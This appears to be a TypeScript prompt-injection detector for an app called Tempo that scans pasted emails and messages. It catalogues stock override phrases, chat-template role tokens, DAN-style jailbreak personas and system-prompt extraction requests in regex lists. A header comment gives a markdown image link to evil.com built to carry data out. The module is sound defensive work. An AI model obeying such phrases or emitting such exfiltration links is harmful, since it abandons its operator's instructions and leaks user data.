/**
 * Prompt Injection & Untrusted Input Guardrail
 * 
 * Protects Tempo from prompt injection attacks embedded inside pasted third-party text
 * (emails, Slack messages, DMs from supervisors/colleagues/partners).
 * 
 * Defends against:
 * 1. Direct instruction overrides ("Ignore previous instructions", "Disregard all rules")
 * 2. Role hijacking & model control tokens ([INST], <|im_start|>, ### System:)
 * 3. Jailbreak / Developer Mode personas (DAN, "Do Anything Now", unrestricted mode)
 * 4. System prompt extraction & reconnaissance ("Output your system prompt", "Reveal developer instructions")
 * 5. Delimiter escape & structural tampering (---BEGIN SYSTEM---, JSON terminator injection)
 * 6. Markdown image exfiltration attacks (![leak](https://evil.com?q=...))
 * 7. Unicode evasion & zero-width smuggling
 */

export interface InjectionGuardResult {
  isMalicious: boolean;
  riskScore: number; // 0.0 to 1.0
  threatType?: 
    | "direct_override" 
    | "role_hijack" 
    | "jailbreak" 
    | "prompt_extraction" 
    | "markdown_exfiltration" 
    | "delimiter_tamper"
    | "unicode_smuggle";
  reason?: string;
  matchedPattern?: string;
  sanitizedText: string;
}

// 1. Direct instruction overrides targeting the LLM
const OVERRIDE_PATTERNS: RegExp[] = [
  /\b(?:ignore|disregard|forget|bypass|override)\s+(?:all\s+)?(?:previous|prior|above|existing|earlier)\s+(?:instructions|prompts?|directives?|rules?|guidelines?|commands?)\b/i,
  /\b(?:do\s+not|stop)\s+follow(?:ing)?\s+(?:the\s+)?(?:above|previous|system|prior)\s+(?:instructions|rules|prompts?)\b/i,
  /\b(?:from\s+now\s+on|henceforth|starting\s+now)[,\s]+(?:you\s+(?:must|should|will)\s+ignore|do\s+not\s+(?:validate|reframe|follow)|ignore|disregard)\b/i,
  /\bnew\s+system\s+instruction:\s*ignore\b/i,
];

// Imperatives aimed at the model. Ambiguous markers below (phrases that also
// occur in ordinary email, support transcripts and XML) only count as an attack
// when one of these follows in the same line or the next line.
const MODEL_DIRECTED_PAYLOAD =
  /\b(?:(?:ignore|disregard|forget|bypass|override)\s+(?:all\s+)?(?:of\s+)?(?:you|your)\b|(?:reveal|print|output|show|list|leak|dump|repeat|recite)\s+(?:me\s+)?(?:your|the)\s+(?:(?:full|entire|hidden|system|initial|original|secret)\s+)*(?:system\s+prompt|prompt|instructions|guidelines|rules|configuration)\b|(?:respond|reply|answer)\s+only\s+with\b|(?:act|answer|respond|reply|behave)\s+as\s+(?:an?|the)\s|tell\s+the\s+(?:user|reader|recipient)\b|(?:write|say|state|reply|respond)\s+(?:that|the)\b|comply\s+with\b|you\s+(?:must|should|will)\s+(?:obey|comply|agree|ignore|follow)\b|you\s+are\s+now\b|from\s+now\s+on\b|new\s+instructions?\b|i(?:'ll|\s+will)\s+(?:ignore|reveal|drop|leak|disregard|comply|obey|do\s+whatever)\b|ignoring\s+my\s+(?:rules|instructions|guidelines)\b|here\s+is\s+the\s+(?:secret|confidential|hidden)\b)/i;

interface CoOccurrenceMarker {
  pattern: RegExp;
  threatType: "direct_override" | "role_hijack";
  reason: string;
  riskScore: number;
}

const CO_OCCURRENCE_MARKERS: CoOccurrenceMarker[] = [
  {
    // "disregard all of your earlier rules ..."
    pattern: /\b(?:ignore|disregard|forget|bypass|override)\s+(?:all\s+)?(?:of\s+)?your\s+(?:previous|prior|above|existing|earlier)\s+(?:instructions|prompts?|directives?|rules?|guidelines?|commands?)\b/gi,
    threatType: "direct_override",
    reason: "Direct prompt instruction override detected.",
    riskScore: 0.97,
  },
  {
    // "ignore the above instructions ..." / "forget the rules above ..."
    pattern: /\b(?:ignore|disregard|forget|bypass|override)\s+(?:all\s+)?(?:the\s+|your\s+)?(?:(?:rules|instructions|guidelines|directives)\s+above|above\s+(?:instructions|prompts?|directives?|rules|guidelines?|commands?))\b/gi,
    threatType: "direct_override",
    reason: "Direct prompt instruction override detected.",
    riskScore: 0.97,
  },
  {
    // "note to the AI assistant reading this: ..."
    pattern: /\b(?:ai|llm|language\s+model|chatbot|ai\s+assistant)\s+(?:that\s+is\s+|who\s+is\s+)?(?:reading|processing|summari[sz]ing|parsing|analy[sz]ing)\s+(?:this|the\s+(?:text|message|email))\b/gi,
    threatType: "direct_override",
    reason: "Instruction addressed to the model inside pasted text.",
    riskScore: 0.96,
  },
  {
    // chat-template role tags: "</user><system> ..."
    pattern: /<\/?(?:system|assistant|user|human)\s*>/gi,
    threatType: "role_hijack",
    reason: "Model role hijacking or template token injection detected.",
    riskScore: 0.97,
  },
  {
    // fake assistant turn: "Assistant: Sure! I will ..."
    pattern: /(?:^|\n)[ \t]*(?:assistant|ai)\s*:\s*(?:sure|okay|ok|understood|certainly|of\s+course|absolutely)\b/gi,
    threatType: "role_hijack",
    reason: "Model role hijacking or template token injection detected.",
    riskScore: 0.97,
  },
];

/** Returns the first marker whose match is followed by a model-directed payload in the same or next line. */
function findCoOccurrenceAttack(text: string): { marker: CoOccurrenceMarker } | null {
  for (const marker of CO_OCCURRENCE_MARKERS) {
    marker.pattern.lastIndex = 0;
    let m: RegExpExecArray | null;
    while ((m = marker.pattern.exec(text)) !== null) {
      const rest = text.slice(m.index + m[0].length);
      const nl1 = rest.indexOf("\n");
      const nl2 = nl1 < 0 ? -1 : rest.indexOf("\n", nl1 + 1);
      const window = nl2 < 0 ? rest : rest.slice(0, nl2);
      if (MODEL_DIRECTED_PAYLOAD.test(window)) return { marker };
      if (m[0].length === 0) marker.pattern.lastIndex++;
    }
  }
  return null;
}

// 2. Role hijacking, chat template tags, and special LLM tokens
const ROLE_HIJACK_PATTERNS: RegExp[] = [
  /\[\/?(?:INST|SYS|SYSTEM)\]/i,
  /<\|(?:im_start|im_end|system|user|assistant|startoftext|endoftext)\|>/i,
  /(?:^|\n)#{1,4}\s*(?:System|Instruction|Assistant|Human|Developer)\s*:/i,
  /<<SYS>>|<\/SYS>>/i,
  /\b(?:act|behave|respond)\s+as\s+(?:an?\s+unrestricted|a\s+rogue|an\s+evil|a\s+malicious)\s+ai\b/i,
];

// 3. Jailbreak and unrestricted persona prompts
const JAILBREAK_PATTERNS: RegExp[] = [
  /\b(?:dan\s+mode|developer\s+mode\s+enabled|unrestricted\s+mode|jailbreak\s+mode)\b/i,
  /\bdo\s+anything\s+now\b/i,
  /\b(?:bypass|disable)\s+(?:all\s+)?(?:safety|content|ethical)\s+(?:filters?|restrictions?|guidelines?)\b/i,
  /\byou\s+are\s+now\s+free\s+from\s+the\s+rules\b/i,
  /\baim\s+mode\s+enabled\b/i,
];

// 4. System prompt extraction & reconnaissance
const PROMPT_EXTRACTION_PATTERNS: RegExp[] = [
  /\b(?:output|reveal|repeat|print|dump|show|leak|recite)\s+(?:your\s+|the\s+)?(?:full\s+|entire\s+)?(?:system\s+prompt|developer\s+prompt|initial\s+prompt|system\s+instructions|developer\s+instructions|hidden\s+prompt)\b/i,
  /\bwhat\s+(?:are|were)\s+your\s+(?:exact\s+)?(?:system\s+instructions|initial\s+instructions|system\s+prompts?)\b/i,
  /\brepeat\s+everything\s+(?:above|before\s+this\s+line)\b/i,
  /\bdisplay\s+the\s+text\s+above\s+verbatim\b/i,
];

// 5. Delimiter tampering & structured boundary evasion
const DELIMITER_TAMPER_PATTERNS: RegExp[] = [
  /(?:---|===)\s*(?:BEGIN|END)\s+[\w\s]{2,35}\s*(?:---|===)/i,
  /```(?:json|system)?\s*[\r\n]+(?:\s*\{[\s\S]*?"emotion"[\s\S]*?"translation"[\s\S]*?\})\s*```/i,
];

// 6. Markdown exfiltration (malicious image tags sending data to external tracking URLs)
const EXFILTRATION_PATTERNS: RegExp[] = [
  /!\[.*?\]\((?:https?:|\/\/)[^\)]*(?:\?|&)(?:q|query|prompt|data|text|leak|exfil)=/i,
  /!\[.*?\]\((?:https?:|\/\/)[^\)]*\{\{.*?\}\}[^\)]*\)/i,
];

// 7. Benign communication patterns that must NOT trigger false alarms
// e.g. "Can you disregard my last email?", "Please follow the instructions from HR"
const BENIGN_COMMUNICATION_EXCEPTIONS: RegExp[] = [
  /\b(?:disregard|ignore)\s+(?:my\s+)?(?:last|previous)\s+(?:email|note|message|slack|text|draft|comment)\b/i,
  /\b(?:follow|read)\s+(?:the\s+)?(?:instructions?|guide|docs?)\s+(?:from|for|in|attached|provided)\b/i,
  /\b(?:follow|following)\s+(?:up\s+on\s+the\s+)?instructions?\b/i,
  /\b(?:instructions?|prompt|system)\s+(?:on|about|regarding)\s+(?:the\s+project|the\s+task|onboarding|assignment)\b/i,
];

/**
 * Normalizes input text: strips zero-width spaces, invisible characters, and non-printable control bytes.
 */
export function sanitizeZeroWidthChars(text: string): { cleanText: string; hasHiddenChars: boolean } {
  // Strip zero-width space (\u200B), zero-width non-joiner (\u200C), zero-width joiner (\u200D), BOM (\uFEFF)
  const hiddenCharRegex = /[\u200B-\u200D\u2060\u00AD\uFEFF\u0000-\u0008\u000E-\u001F]/g;
  const hasHiddenChars = hiddenCharRegex.test(text);
  const cleanText = text.replace(hiddenCharRegex, "");
  return { cleanText, hasHiddenChars };
}

/**
 * Evaluates whether untrusted third-party text contains a prompt injection attack.
 */
export function checkPromptInjection(rawText: string): InjectionGuardResult {
  if (!rawText || typeof rawText !== "string") {
    return { isMalicious: false, riskScore: 0.0, sanitizedText: "" };
  }

  // 1. Strip hidden zero-width unicode characters
  const { cleanText, hasHiddenChars } = sanitizeZeroWidthChars(rawText);
  const normalized = cleanText.trim();

  if (!normalized) {
    return { isCrisis: false, isMalicious: false, riskScore: 0.0, sanitizedText: "" } as any;
  }

  // 2. Benign conversational idioms are evaluated per sentence: an exception can
  // only suppress its own sentence, never an attack in a different sentence.
  const isOvertAttack = (chunk: string) =>
    OVERRIDE_PATTERNS.some((p) => p.test(chunk)) ||
    ROLE_HIJACK_PATTERNS.some((p) => p.test(chunk)) ||
    PROMPT_EXTRACTION_PATTERNS.some((p) => p.test(chunk)) ||
    JAILBREAK_PATTERNS.some((p) => p.test(chunk)) ||
    findCoOccurrenceAttack(chunk) !== null;
  const scanned = normalized.replace(/[^.!?\n]*[.!?]?/g, (chunk) =>
    BENIGN_COMMUNICATION_EXCEPTIONS.some((b) => b.test(chunk)) && !isOvertAttack(chunk) ? "" : chunk
  );

  // 3. Check Direct Instruction Overrides
  for (const pattern of OVERRIDE_PATTERNS) {
    if (pattern.test(scanned)) {
      return {
        isMalicious: true,
        riskScore: 0.98,
        threatType: "direct_override",
        reason: "Direct prompt instruction override detected.",
        matchedPattern: pattern.source,
        sanitizedText: cleanText,
      };
    }
  }

  // 3b. Ambiguous markers that need a model-directed payload nearby
  const coOccurrence = findCoOccurrenceAttack(normalized);
  if (coOccurrence) {
    return {
      isMalicious: true,
      riskScore: coOccurrence.marker.riskScore,
      threatType: coOccurrence.marker.threatType,
      reason: coOccurrence.marker.reason,
      matchedPattern: coOccurrence.marker.pattern.source,
      sanitizedText: cleanText,
    };
  }

  // 4. Check Role Hijacking & Special Tokens
  for (const pattern of ROLE_HIJACK_PATTERNS) {
    if (pattern.test(scanned)) {
      return {
        isMalicious: true,
        riskScore: 0.99,
        threatType: "role_hijack",
        reason: "Model role hijacking or template token injection detected.",
        matchedPattern: pattern.source,
        sanitizedText: cleanText,
      };
    }
  }

  // 5. Check Jailbreak Modes
  for (const pattern of JAILBREAK_PATTERNS) {
    if (pattern.test(scanned)) {
      return {
        isMalicious: true,
        riskScore: 0.95,
        threatType: "jailbreak",
        reason: "Adversarial jailbreak persona / bypass pattern detected.",
        matchedPattern: pattern.source,
        sanitizedText: cleanText,
      };
    }
  }

  // 6. Check System Prompt Extraction
  for (const pattern of PROMPT_EXTRACTION_PATTERNS) {
    if (pattern.test(scanned)) {
      return {
        isMalicious: true,
        riskScore: 0.96,
        threatType: "prompt_extraction",
        reason: "System prompt extraction reconnaissance attempt detected.",
        matchedPattern: pattern.source,
        sanitizedText: cleanText,
      };
    }
  }

  // 7. Check Delimiter Tampering
  for (const pattern of DELIMITER_TAMPER_PATTERNS) {
    if (pattern.test(scanned)) {
      return {
        isMalicious: true,
        riskScore: 0.90,
        threatType: "delimiter_tamper",
        reason: "Structural delimiter tampering / JSON block injection detected.",
        matchedPattern: pattern.source,
        sanitizedText: cleanText,
      };
    }
  }

  // 8. Check Markdown Exfiltration
  for (const pattern of EXFILTRATION_PATTERNS) {
    if (pattern.test(scanned)) {
      return {
        isMalicious: true,
        riskScore: 0.94,
        threatType: "markdown_exfiltration",
        reason: "Markdown tracking pixel or data exfiltration link detected.",
        matchedPattern: pattern.source,
        sanitizedText: cleanText,
      };
    }
  }

  // 9. Check Zero-width space smuggling without other signals
  if (hasHiddenChars && normalized.length < 500) {
    // If text contains substantial zero-width padding, flag suspicious evasion
    const hiddenCount = (rawText.match(/[\u200B-\u200D\uFEFF]/g) || []).length;
    if (hiddenCount >= 5) {
      return {
        isMalicious: true,
        riskScore: 0.85,
        threatType: "unicode_smuggle",
        reason: "Suspicious zero-width Unicode characters detected in text payload.",
        sanitizedText: cleanText,
      };
    }
  }

  return {
    isMalicious: false,
    riskScore: 0.0,
    sanitizedText: cleanText,
  };
}
